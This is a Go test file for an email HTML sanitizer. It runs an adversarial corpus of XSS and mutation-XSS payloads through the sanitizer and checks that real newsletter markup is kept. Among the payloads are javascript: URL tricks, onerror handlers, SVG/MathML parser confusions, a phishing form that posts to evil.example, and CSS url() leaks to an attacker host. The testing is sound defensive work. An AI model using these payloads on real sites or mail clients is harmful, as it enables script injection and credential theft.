package mailhtml

import (
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"testing"

	"golang.org/x/net/html"
)

// attackCase is one hostile input with a stated attack. Every case is checked
// twice: by string (belt) and by assertInert's re-parse of the output (braces),
// because a string check alone can be fooled by an entity the browser decodes.
type attackCase struct {
	id     string
	attack string
	in     string
	// mustNotContain is matched case-insensitively against the output.
	mustNotContain []string
	// mustContain pins the benign part of the input that has to survive, so
	// a policy that "wins" by deleting everything fails.
	mustContain []string
}

// attackCorpus ports packages/core/src/testing/htmlCorpus.ts (the client layer's
// adversarial corpus) and adds the vectors that target THIS layer's specific
// machinery: a tokenizer rather than a tree builder, bluemonday's CSS parser
// and its escape decoding, and the URL pattern matching.
var attackCorpus = []attackCase{
	// --- script execution -------------------------------------------------
	{id: "script-tag", attack: "a bare <script> runs on render",
		in:             `<p>hi</p><script>window.parent.location='https://evil'</script>`,
		mustNotContain: []string{"<script", "window.parent"}, mustContain: []string{"<p>hi</p>"}},
	{id: "script-split", attack: "<scr<script>ipt> reassembles after a naive strip",
		in: `<scr<script>ipt>alert(1)</scr</script>ipt>`, mustNotContain: []string{"<script"}},
	{id: "script-nul", attack: "a NUL inside the tag name",
		in: "<scr\x00ipt>alert(1)</scr\x00ipt>", mustNotContain: []string{"<script"}},
	{id: "img-onerror", attack: "onerror fires when the image 404s",
		in: `<img src="x" onerror="alert(document.cookie)">`, mustNotContain: []string{"onerror", "alert"}},
	{id: "img-onerror-unquoted", attack: "unquoted handler with a valid src",
		in:             `<img src=https://ok.example/a.png onerror=alert(1)>`,
		mustNotContain: []string{"onerror", "alert"}, mustContain: []string{`src="https://ok.example/a.png"`}},
	{id: "handler-uppercase", attack: "attribute names are case-insensitive",
		in: `<a href="https://ok.example" OnClick="alert(1)">x</a>`, mustNotContain: []string{"onclick", "alert"}},
	{id: "handler-on-div", attack: "any element, any on* attribute",
		in: `<div onmouseover=alert(1)>x</div>`, mustNotContain: []string{"onmouseover", "alert"}, mustContain: []string{"x"}},
	{id: "attr-breakout", attack: "a quote in an attribute value closes it and injects markup",
		in:             `<img src="https://ok.example/a.png" alt='"><script>alert(1)</script>'>`,
		mustNotContain: []string{"<script"}},

	// --- URL schemes ------------------------------------------------------
	{id: "href-javascript", attack: "javascript: link",
		in: `<a href="javascript:alert(1)">click</a>`, mustNotContain: []string{"javascript"}, mustContain: []string{"click"}},
	{id: "href-javascript-case", attack: "scheme matching is case-insensitive in browsers",
		in: `<a href="JaVaScRiPt:alert(1)">x</a>`, mustNotContain: []string{"javascript"}},
	{id: "href-javascript-entities", attack: "the scheme spelled as character references",
		in:             `<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">x</a><a href="javascript&colon;alert(2)">y</a>`,
		mustNotContain: []string{"javascript", "alert", "&#106"}},
	{id: "href-javascript-tab", attack: "browsers delete tab/newline inside the scheme",
		in: "<a href=\"jav&#x09;ascript:alert(1)\">x</a><a href=\"java\nscript:alert(2)\">y</a>", mustNotContain: []string{"script:", "alert"}},
	{id: "href-javascript-leading-control", attack: "browsers strip leading C0 controls",
		in: "<a href=\"\x01javascript:alert(1)\">x</a><a href=\" \tjavascript:alert(2)\">y</a>", mustNotContain: []string{"javascript"}},
	{id: "href-vbscript", attack: "legacy IE scheme",
		in: `<a href="vbscript:msgbox(1)">x</a>`, mustNotContain: []string{"vbscript"}},
	{id: "href-data-html", attack: "data:text/html is a same-document script vector",
		in: `<a href="data:text/html,<script>alert(1)</script>">x</a>`, mustNotContain: []string{"data:", "<script"}},
	{id: "href-relative", attack: "a relative URL resolves against the app",
		in: `<a href="/jmap/session">x</a><a href="//evil.example/">y</a>`, mustNotContain: []string{"href"}},
	{id: "img-src-javascript", attack: "javascript: as an image source",
		in: `<img src="javascript:alert(1)">`, mustNotContain: []string{"javascript"}},
	{id: "img-src-svg-data", attack: "data:image/svg+xml carries a script grammar",
		in: `<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">`, mustNotContain: []string{"svg+xml"}},
	{id: "srcset", attack: "srcset is a second URL carrier outside the image pipeline",
		in: `<img src="data:image/png;base64,AA==" srcset="https://evil.example/p.png 1x">`, mustNotContain: []string{"srcset", "evil"}},
	{id: "anchor-ping", attack: "ping= beacons on click",
		in: `<a href="https://ok.example" ping="https://evil.example/track">x</a>`, mustNotContain: []string{"ping", "evil"}},
	{id: "table-background", attack: "background= fetches outside the image pipeline",
		in: `<table background="https://evil.example/t.gif"><tr><td>x</td></tr></table>`, mustNotContain: []string{"background", "evil"}},
	{id: "base-tag", attack: "<base> rebases every relative URL",
		in: `<base href="https://evil.example/"><a href="pay.html">Pay</a>`, mustNotContain: []string{"<base", "evil"}, mustContain: []string{"Pay"}},
	{id: "meta-refresh", attack: "navigation hijack",
		in: `<meta http-equiv="refresh" content="0;url=javascript:alert(1)">`, mustNotContain: []string{"<meta", "refresh"}},
	{id: "link-stylesheet", attack: "remote stylesheet",
		in: `<link rel="stylesheet" href="https://evil.example/s.css"><p>x</p>`, mustNotContain: []string{"<link", "evil"}},

	// --- nested contexts and forms ----------------------------------------
	{id: "iframe-srcdoc", attack: "srcdoc is a whole document with its own scripts",
		in: `<iframe srcdoc="<script>alert(1)</script>"></iframe>`, mustNotContain: []string{"iframe", "srcdoc", "alert"}},
	{id: "object-embed", attack: "plugin surface",
		in: `<object data="https://evil.example/x.swf"><p>fallback</p></object><embed src="https://evil.example/x">`, mustNotContain: []string{"<object", "<embed", "evil"}},
	{id: "credential-form", attack: "a phishing form inside the reading pane",
		in:             `<form action="https://evil.example/steal" method="post"><input name="password" type="password"><button formaction="https://evil.example">Go</button></form>`,
		mustNotContain: []string{"<form", "<input", "<button", "evil", "formaction"}},
	{id: "dom-clobber", attack: "id/name are DOM-clobbering handles",
		in: `<a id="cookie" name="body" class="x">x</a>`, mustNotContain: []string{"id=", "name=", "class="}},

	// --- foreign content and mutation XSS ---------------------------------
	{id: "svg-onload", attack: "SVG is foreign content with its own onload",
		in: `<svg onload="alert(1)"><circle r="10"/></svg>`, mustNotContain: []string{"<svg", "onload", "alert"}},
	{id: "svg-foreignobject", attack: "foreignObject re-enters HTML inside SVG",
		in:             `<svg><foreignObject><img src=x onerror=alert(1)><p>hidden</p></foreignObject></svg><p>shown</p>`,
		mustNotContain: []string{"svg", "foreignobject", "onerror", "hidden"}, mustContain: []string{"shown"}},
	{id: "mxss-mglyph", attack: "DOMPurify 2.0.0 bypass: style is raw text in HTML, markup in MathML",
		in: `<svg><mglyph><style><img src=x onerror=alert(1)></style></mglyph></svg>`, mustNotContain: []string{"onerror", "alert", "<style"}},
	{id: "mxss-math-mtext", attack: "namespace confusion through mtext/table",
		in: `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>`, mustNotContain: []string{"onerror", "alert", "<math"}},
	{id: "mxss-noscript", attack: "noscript is raw text with scripting on, markup with it off",
		in: `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`, mustNotContain: []string{"onerror", "alert(1)"}},
	{id: "mxss-template", attack: "template content is inert until cloned",
		in: `<template><img src=x onerror=alert(1)><p>inert</p></template><p>live</p>`, mustNotContain: []string{"template", "onerror", "inert"}, mustContain: []string{"live"}},
	{id: "mxss-select-style", attack: "CVE-2021-42576: select/option/style differential",
		in: `<select><option><style><img src=x onerror=alert(1)></style></option></select>`, mustNotContain: []string{"onerror", "alert", "<style", "<select"}},
	{id: "mxss-title-textarea", attack: "RCDATA elements re-parsed as markup",
		in: `<title><img src=x onerror=alert(1)></title><textarea><img src=x onerror=alert(2)></textarea>`, mustNotContain: []string{"<img", "<title", "<textarea"}},
	{id: "mxss-xmp", attack: "xmp is raw text",
		in: `<xmp><img src=x onerror=alert(1)></xmp><p>after</p>`, mustNotContain: []string{"<img", "<xmp"}, mustContain: []string{"after"}},
	{id: "mxss-comment", attack: "a comment the browser ends earlier than the sanitizer",
		in: `<!--[if]><img src=x onerror=alert(1)>--><p>x</p><!-- --!><img src=y onerror=alert(2)>-->`, mustNotContain: []string{"onerror", "alert", "<!--"}},
	{id: "entities-stay-text", attack: "escaped markup must never be decoded back into markup",
		in: `<p>&lt;script&gt;alert(1)&lt;/script&gt;</p>`, mustNotContain: []string{"<script"}, mustContain: []string{"&lt;script&gt;"}},

	// --- Outlook conditional comments -------------------------------------
	{id: "outlook-conditional-hidden", attack: "markup inside a downlevel-hidden conditional comment",
		in: `<!--[if mso]><script>alert(1)</script><table><tr><td>mso only</td></tr></table><![endif]--><p>everyone</p>`, mustNotContain: []string{"<script", "mso only"}, mustContain: []string{"everyone"}},
	{id: "outlook-conditional-revealed", attack: "downlevel-revealed content must stay visible, its markers must go",
		in: `<!--[if !mso]><!--><p>not outlook</p><!--<![endif]-->`, mustNotContain: []string{"<!", "endif"}, mustContain: []string{"<p>not outlook</p>"}},

	// --- CSS --------------------------------------------------------------
	{id: "style-element", attack: "Spy Sheets: attribute selectors + url() leak content",
		in: `<style>input[value^="a"]{background:url(https://evil.example/a)}</style><p>x</p>`, mustNotContain: []string{"<style", "evil"}, mustContain: []string{"<p>x</p>"}},
	{id: "style-import", attack: "@import fetches a remote sheet",
		in: `<style>@import url('https://evil.example/s.css');</style>`, mustNotContain: []string{"import", "evil"}},
	{id: "inline-background-url", attack: "tracking pixel in inline CSS",
		in: `<div style="background:url(https://evil.example/pixel.gif);color:red">x</div>`, mustNotContain: []string{"url(", "evil"}, mustContain: []string{"color: red"}},
	{id: "inline-url-hex-escape", attack: "url( spelled with a CSS hex escape",
		in: `<div style="background:\75 rl(https://evil.example/p.gif)">x</div><div style="background:u\72l(https://evil.example/q.gif)">y</div>`, mustNotContain: []string{"evil", "style="}},
	{id: "inline-url-plain-escape", attack: "url( spelled with a non-hex escape",
		in: `<div style="background:u\rl(https://evil.example/p.gif)">x</div>`, mustNotContain: []string{"evil", "style="}},
	{id: "inline-property-escape", attack: "the property name spelled with an escape",
		in: `<div style="b\61ckground-image:url(https://evil.example/p.gif)">x</div>`, mustNotContain: []string{"evil", "style="}},
	{id: "inline-expression", attack: "IE expression()",
		in: `<div style="width:expression(alert(1))">x</div>`, mustNotContain: []string{"expression", "alert"}},
	{id: "inline-behavior", attack: "legacy binding of code to elements",
		in: `<div style="behavior:url(x.htc);-moz-binding:url(x.xml#xss)">x</div>`, mustNotContain: []string{"behavior", "binding", "url("}},
	{id: "inline-quoted-url", attack: "url() hidden behind quotes and entities",
		in: `<div style="background:url(&quot;javascript:alert(1)&quot;)">x</div>`, mustNotContain: []string{"javascript", "url("}},
	{id: "inline-comment-smuggle", attack: "a comment splits a keyword past a substring check",
		in: `<div style="background:ur/**/l(https://evil.example/p.gif)">x</div>`, mustNotContain: []string{"evil"}},
	{id: "position-fixed-overlay", attack: "a message may not float content over the app",
		in: `<div style="position:fixed;top:0;left:0;z-index:999;width:100%;background:#fff">SPOOF</div>`, mustNotContain: []string{"position", "z-index", "top:"}, mustContain: []string{"width: 100%", "background: #fff"}},
}

func TestAttackCorpusIsNeutralized(t *testing.T) {
	for _, c := range attackCorpus {
		t.Run(c.id, func(t *testing.T) {
			out := Sanitize(c.in)
			assertInert(t, out)
			lower := strings.ToLower(out)
			for _, bad := range c.mustNotContain {
				if strings.Contains(lower, strings.ToLower(bad)) {
					t.Errorf("%s: output still contains %q\nin:  %q\nout: %q", c.attack, bad, c.in, out)
				}
			}
			for _, good := range c.mustContain {
				if !strings.Contains(out, good) {
					t.Errorf("%s: benign content %q was lost\nin:  %q\nout: %q", c.attack, good, c.in, out)
				}
			}
		})
	}
}

// What the policy KEEPS is half the contract. Each of these is something a
// Gmail-class reader renders and our own client keeps, so the server layer
// removing it would be a silent rendering regression.
func TestEmailMarkupSurvives(t *testing.T) {
	cases := []struct {
		name, in string
		want     []string
	}{
		{"table layout attributes",
			`<table width="600" border="0" cellpadding="0" cellspacing="0" align="center" bgcolor="#ffffff"><tr><td valign="top" colspan="2" nowrap>x</td></tr></table>`,
			[]string{`width="600"`, `cellpadding="0"`, `cellspacing="0"`, `align="center"`, `bgcolor="#ffffff"`, `valign="top"`, `colspan="2"`, `nowrap`}},
		{"inline styles",
			`<td style="padding:12px 24px;font-size:16px;line-height:24px;color:#444;border-radius:4px;background-color:rgb(26, 115, 232)">x</td>`,
			[]string{"padding: 12px 24px", "font-size: 16px", "line-height: 24px", "color: #444", "border-radius: 4px", "background-color: rgb(26, 115, 232)"}},
		{"calc and clamp", `<div style="width:calc(100% - 20px);font-size:clamp(12px, 2vw, 16px)">x</div>`,
			[]string{"width: calc(100% - 20px)", "font-size: clamp(12px, 2vw, 16px)"}},
		{"web link", `<a href="https://www.example.com/?a=1&amp;b=2">x</a>`, []string{`href="https://www.example.com/?a=1&amp;b=2"`}},
		{"mailto and tel", `<a href="mailto:a@example.com">m</a><a href="tel:+541155555555">t</a>`,
			[]string{`href="mailto:a@example.com"`, `href="tel:+541155555555"`}},
		{"remote image kept for the client's proxy pipeline", `<img src="https://cdn.example.com/logo.png" width="160" alt="Logo">`,
			[]string{`src="https://cdn.example.com/logo.png"`, `width="160"`, `alt="Logo"`}},
		{"remote image with a raw space", `<img src="https://cdn.example.com/My Logo.png">`,
			[]string{`src="https://cdn.example.com/My Logo.png"`}},
		{"cid inline image kept for the client to resolve", `<img src="cid:logo@example.com">`, []string{`src="cid:logo@example.com"`}},
		{"raster data image", `<img src="data:image/png;base64,iVBORw0KGgo=">`, []string{`src="data:image/png;base64,iVBORw0KGgo="`}},
		{"blockquote cite", `<blockquote cite="https://example.com/thread">quoted</blockquote>`, []string{`cite="https://example.com/thread"`, "quoted"}},
		{"font element", `<font face="Arial" size="2" color="#333333">x</font>`, []string{`face="Arial"`, `size="2"`, `color="#333333"`}},
		{"lists and text structure", `<ol start="3" type="a"><li value="4">x</li></ol><h1>t</h1><pre>c</pre><hr>`,
			[]string{`start="3"`, `type="a"`, `value="4"`, "<h1>t</h1>", "<pre>c</pre>", "<hr>"}},
		{"element whose attributes all failed keeps its structure", `<td onclick="x">cell</td>`, []string{"<td>cell</td>"}},
		{"important is kept, as the client keeps it", `<td style="width:600px !important">x</td>`, []string{"width: 600px !important"}},
		{"display none preheader", `<span style="display:none;max-height:0;overflow:hidden">pre</span>`,
			[]string{"display: none", "max-height: 0", "overflow: hidden", "pre"}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			out := Sanitize(c.in)
			assertInert(t, out)
			for _, w := range c.want {
				if !strings.Contains(out, w) {
					t.Errorf("%q was lost\nin:  %q\nout: %q", w, c.in, out)
				}
			}
		})
	}
}

// A representative real newsletter — Mailchimp-style nested tables, inline
// styles, a head <style> with media queries, Outlook conditional comments, a
// hidden preheader, remote and cid: images, tracking pixel — keeps its
// structure: every table, row and cell, the layout attributes that size and
// color them, the images the client will proxy or resolve, and every link.
func TestNewsletterKeepsItsStructure(t *testing.T) {
	in := readFixture(t, "newsletter.html")
	out := Sanitize(in)
	assertInert(t, out)

	origDoc := parseDoc(t, in)
	outDoc := parseDoc(t, out)

	// Structure: element counts of everything the policy allows must match
	// exactly. A tag the policy refuses (style, meta, title) is expected to
	// disappear and is not counted.
	for _, tag := range []string{"table", "tr", "td", "img", "a", "p", "b", "s", "strong", "em", "br", "span", "center"} {
		if got, want := countElements(outDoc, tag), countElements(origDoc, tag); got != want {
			t.Errorf("<%s> count = %d, want %d (the original's)", tag, got, want)
		}
	}

	// Attributes that carry the layout.
	for _, attr := range []string{"width", "height", "align", "valign", "bgcolor", "cellpadding", "cellspacing", "border", "alt"} {
		if got, want := countAttr(outDoc, attr), countAttr(origDoc, attr); got != want {
			t.Errorf("%s= count = %d, want %d", attr, got, want)
		}
	}

	// Every style attribute survives, and the declarations in it: the fixture
	// uses only the inline-CSS dialect real newsletters use, all of it inside
	// the allowlist, so nothing should have been dropped.
	if got, want := countAttr(outDoc, "style"), countAttr(origDoc, "style"); got != want {
		t.Errorf("style= count = %d, want %d", got, want)
	}
	if got, want := countDeclarations(outDoc), countDeclarations(origDoc); got != want {
		t.Errorf("inline CSS declarations = %d, want %d", got, want)
	}

	// Every link and image URL, untouched (the client's proxy pipeline keys on
	// the exact URL).
	for _, u := range []string{
		`href="https://www.example.com/?utm_source=newsletter&amp;utm_medium=email"`,
		`href="https://www.example.com/unsubscribe?u=abc&amp;e=def"`,
		`href="mailto:ayuda@example.com"`,
		`src="https://cdn.example.com/brand/logo.png"`,
		`src="cid:producto2@example.com"`,
		`src="https://track.example.com/open.gif?u=abc"`,
	} {
		if !strings.Contains(out, u) {
			t.Errorf("URL lost: %s", u)
		}
	}

	// The visible text is the same text, word for word.
	if got, want := visibleText(outDoc), visibleText(origDoc); got != want {
		t.Errorf("visible text changed\nwant: %q\ngot:  %q", want, got)
	}

	// What must be gone.
	for _, gone := range []string{"<style", "@media", "<meta", "<title", "[if mso]", "class=", "role="} {
		if strings.Contains(out, gone) {
			t.Errorf("output still contains %q", gone)
		}
	}
}

// TestPolicyMirrorsTheClient pins the server allowlists to the client's
// (packages/core/src/mail/html/policy.ts). The two layers are meant to be the same
// policy written twice in two languages; if they drift, either the server
// silently degrades rendering (stricter) or stops being a layer (looser). A
// change to one list must be a change to both, and this test is what says so.
func TestPolicyMirrorsTheClient(t *testing.T) {
	src, err := os.ReadFile(filepath.Join("..", "..", "packages", "core", "src", "mail", "html", "policy.ts"))
	if err != nil {
		t.Fatalf("reading the client policy: %v", err)
	}
	ts := string(src)

	compare := func(name string, goList []string) {
		t.Helper()
		tsList := tsStringList(t, ts, name)
		a, b := sorted(goList), sorted(tsList)
		if strings.Join(a, ",") != strings.Join(b, ",") {
			t.Errorf("%s differs between layers\n go: %v\n ts: %v", name, a, b)
		}
	}
	compare("EMAIL_ALLOWED_TAGS", AllowedTags)
	compare("EMAIL_ALLOWED_ATTRIBUTES", AllowedAttributes)
	compare("EMAIL_ALLOWED_CSS_PROPERTIES", AllowedCSSProperties)

	var fns []string
	for f := range allowedCSSFunctions {
		fns = append(fns, f)
	}
	compare("EMAIL_ALLOWED_CSS_FUNCTIONS", fns)
}

// tsStringList extracts the string literals of `export const NAME ... = [ ... ]`
// (or `new Set([ ... ])`) from policy.ts.
func tsStringList(t *testing.T, ts, name string) []string {
	t.Helper()
	start := strings.Index(ts, "export const "+name)
	if start < 0 {
		t.Fatalf("%s not found in policy.ts", name)
	}
	body := ts[start:]
	// The literal starts after the "=" — the type annotation before it
	// ("readonly string[]") has brackets of its own.
	eq := strings.Index(body, "=")
	if eq < 0 {
		t.Fatalf("%s: no initializer found", name)
	}
	body = body[eq:]
	open := strings.Index(body, "[")
	end := strings.Index(body, "]")
	if open < 0 || end < open {
		t.Fatalf("%s: no array literal found", name)
	}
	var out []string
	for _, m := range regexp.MustCompile(`"([^"]*)"`).FindAllStringSubmatch(body[open:end], -1) {
		out = append(out, m[1])
	}
	if len(out) == 0 {
		t.Fatalf("%s: empty list extracted", name)
	}
	return out
}

func sorted(in []string) []string {
	out := append([]string(nil), in...)
	sort.Strings(out)
	return out
}

func TestSanitizeEmpty(t *testing.T) {
	if got := Sanitize(""); got != "" {
		t.Errorf("Sanitize(\"\") = %q", got)
	}
}

// FuzzSanitize hunts for any input whose sanitized output violates the policy
// once re-parsed by a real tree builder — the mXSS shape — not merely for
// panics. The seed set is the attack corpus and the newsletter.
func FuzzSanitize(f *testing.F) {
	for _, c := range attackCorpus {
		f.Add(c.in)
	}
	if b, err := os.ReadFile(filepath.Join("testdata", "newsletter.html")); err == nil {
		f.Add(string(b))
	}
	f.Fuzz(func(t *testing.T, in string) {
		assertInert(t, Sanitize(in))
	})
}

// --- helpers -------------------------------------------------------------

func readFixture(t testing.TB, name string) string {
	t.Helper()
	b, err := os.ReadFile(filepath.Join("testdata", name)) //nolint:gosec // fixed test-data path
	if err != nil {
		t.Fatalf("reading fixture: %v", err)
	}
	return string(b)
}

func parseDoc(t testing.TB, s string) *html.Node {
	t.Helper()
	doc, err := html.Parse(strings.NewReader(s))
	if err != nil {
		t.Fatalf("parse: %v", err)
	}
	return doc
}

func walk(n *html.Node, fn func(*html.Node)) {
	fn(n)
	for c := n.FirstChild; c != nil; c = c.NextSibling {
		walk(c, fn)
	}
}

func countElements(doc *html.Node, tag string) int {
	n := 0
	walk(doc, func(x *html.Node) {
		if x.Type == html.ElementNode && x.Data == tag {
			n++
		}
	})
	return n
}

func countAttr(doc *html.Node, attr string) int {
	n := 0
	walk(doc, func(x *html.Node) {
		if x.Type != html.ElementNode || x.Data == "meta" || x.Data == "html" || x.Data == "body" {
			return
		}
		for _, a := range x.Attr {
			if a.Key == attr {
				n++
			}
		}
	})
	return n
}

func countDeclarations(doc *html.Node) int {
	n := 0
	walk(doc, func(x *html.Node) {
		if x.Type != html.ElementNode || x.Data == "body" {
			return
		}
		for _, a := range x.Attr {
			if a.Key == "style" {
				for _, d := range strings.Split(a.Val, ";") {
					if strings.TrimSpace(d) != "" {
						n++
					}
				}
			}
		}
	})
	return n
}

// invisibleSubtrees are the elements whose content a browser does not render
// as body text, or that BOTH sanitizer layers drop whole (see skippedSubtrees
// and DOMPurify's FORBID_CONTENTS) — so their text is not "visible text" in
// either the original or the sanitized document.
var invisibleSubtrees = map[string]bool{
	"head": true, "script": true, "style": true, "title": true, "noscript": true,
	"template": true, "svg": true, "math": true, "audio": true, "video": true,
	"xmp": true, "plaintext": true, "iframe": true, "object": true, "applet": true,
	"noembed": true, "noframes": true, "frameset": true, "frame": true,
}

// visibleText extracts what a reader sees as text, whitespace-collapsed. Both
// sides are taken from a tree-builder parse, so the comparison is between what
// a browser would render for the original and for the sanitized markup.
func visibleText(doc *html.Node) string {
	var b strings.Builder
	var rec func(*html.Node)
	rec = func(n *html.Node) {
		if n.Type == html.ElementNode && (invisibleSubtrees[n.Data] || n.Namespace != "") {
			return
		}
		if n.Type == html.TextNode {
			b.WriteString(n.Data)
			b.WriteString(" ")
		}
		for c := n.FirstChild; c != nil; c = c.NextSibling {
			rec(c)
		}
	}
	rec(doc)
	return strings.Join(strings.Fields(b.String()), " ")
}
